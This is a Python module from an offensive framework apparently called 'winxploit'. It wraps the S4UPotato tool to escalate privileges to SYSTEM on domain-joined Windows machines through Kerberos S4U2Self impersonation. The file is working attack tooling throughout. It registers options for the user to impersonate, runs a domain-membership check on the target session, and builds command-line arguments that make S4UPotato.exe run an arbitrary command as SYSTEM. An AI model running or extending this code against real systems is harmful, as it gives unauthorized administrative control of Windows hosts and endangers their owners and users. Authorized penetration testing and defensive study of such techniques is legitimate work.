"""
winxploit.modules.escalation.potato.s4u_potato - S4UPotato
============================================================

Implements the S4UPotato privilege escalation technique which uses
Kerberos S4U2Self ticket impersonation to obtain a service ticket for
a privileged user on the local machine.

**Mechanism**: S4UPotato exploits the S4U2Self Kerberos extension,
which allows a service to request a service ticket on behalf of any
user.  By requesting a ticket for a privileged account (such as the
local Administrator), the tool can impersonate that identity without
knowing its credentials.

This technique requires a **domain-joined** machine because S4U2Self
relies on Kerberos infrastructure and the machine's domain account.

Affected OS: Windows 10/11 (domain-joined), Windows Server 2016-2022
(domain-joined).

MITRE ATT&CK: T1134.001 (Access Token Manipulation: Token Impersonation)
               T1558 (Steal or Forge Kerberos Tickets)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

from typing import Any

from winxploit.core.module_base import (
    OpsecRating,
    OptionType,
    Reliability,
)
from winxploit.core.module_result import CheckResult
from winxploit.modules.escalation.potato.base import PotatoModuleBase


class S4UPotato(PotatoModuleBase):
    """S4UPotato privilege escalation via Kerberos S4U2Self ticket
    impersonation.

    Requests a Kerberos service ticket on behalf of a privileged user
    using the S4U2Self extension.  This requires a domain-joined machine
    and SeImpersonatePrivilege.  Useful when pipe-based and DCOM-based
    Potato methods are blocked.
    """

    # -- Module metadata ---------------------------------------------------

    name = "escalation/potato/s4u_potato"
    description = (
        "S4UPotato -- Kerberos S4U2Self ticket impersonation for "
        "SYSTEM escalation on domain-joined Windows"
    )
    authors = ["Hackchive Labs"]
    references = [
        "https://attack.mitre.org/techniques/T1134/001/",
        "https://attack.mitre.org/techniques/T1558/",
    ]
    mitre_attack = ["T1134.001", "T1558"]
    required_privileges = ["SeImpersonatePrivilege"]
    opsec_rating = OpsecRating.LOW
    opsec_artifacts = [
        "Binary upload to target filesystem",
        "Process creation (S4UPotato executable)",
        "Kerberos S4U2Self TGS request",
    ]
    reliability = Reliability.EXPERIMENTAL
    affected_os = [
        "Windows 10 (domain-joined)",
        "Windows 11 (domain-joined)",
        "Windows Server 2016 (domain-joined)",
        "Windows Server 2019 (domain-joined)",
        "Windows Server 2022 (domain-joined)",
    ]

    variant_name = "s4u_potato"
    variant_binary = "S4UPotato.exe"

    # -- Options -----------------------------------------------------------

    def _register_options(self) -> None:
        super()._register_options()
        self.register_option(
            name="IMPERSONATE_USER",
            description="User to impersonate via S4U2Self (e.g. Administrator)",
            option_type=OptionType.STRING,
            required=False,
            default="Administrator",
        )
        self.register_option(
            name="SPN",
            description="Service Principal Name for the S4U2Self request",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="DOMAIN",
            description="Target domain (auto-detected if empty)",
            option_type=OptionType.STRING,
            required=False,
        )

    # -- Check -------------------------------------------------------------

    async def check(self, session: Any) -> CheckResult:
        """Verify SeImpersonatePrivilege and confirm domain membership."""
        base_check = await super().check(session)
        if not base_check.vulnerable:
            return base_check

        try:
            # Verify domain membership
            stdout, _, _ = await self._exec(
                session,
                "wmic computersystem get PartOfDomain /value",
            )
            if stdout:
                for line in stdout.splitlines():
                    if "PartOfDomain=" in line:
                        value = line.split("=")[1].strip().lower()
                        if value == "true":
                            return CheckResult.likely_vulnerable(
                                confidence=0.80,
                                details=(
                                    "SeImpersonatePrivilege present and "
                                    "machine is domain-joined.  "
                                    "S4UPotato should be effective."
                                ),
                            )
                        return CheckResult.not_vulnerable(
                            details=(
                                "Machine is not domain-joined; "
                                "S4UPotato requires Kerberos infrastructure.  "
                                "Consider GodPotato or CoercedPotato instead."
                            ),
                        )

        except Exception:
            pass

        return CheckResult.likely_vulnerable(
            confidence=0.50,
            details=(
                "SeImpersonatePrivilege present but domain membership "
                "could not be confirmed."
            ),
        )

    # -- Command args ------------------------------------------------------

    def _build_command_args(self) -> str:
        """Build S4UPotato command-line arguments."""
        command = self.get_option("COMMAND")
        impersonate_user = self.get_option("IMPERSONATE_USER")
        spn = self.get_option("SPN")
        domain = self.get_option("DOMAIN")

        args = [
            f'-cmd "{command}"',
        ]

        if impersonate_user:
            args.append(f'-u "{impersonate_user}"')

        if spn:
            args.append(f'-spn "{spn}"')

        if domain:
            args.append(f'-d "{domain}"')

        return " ".join(args)
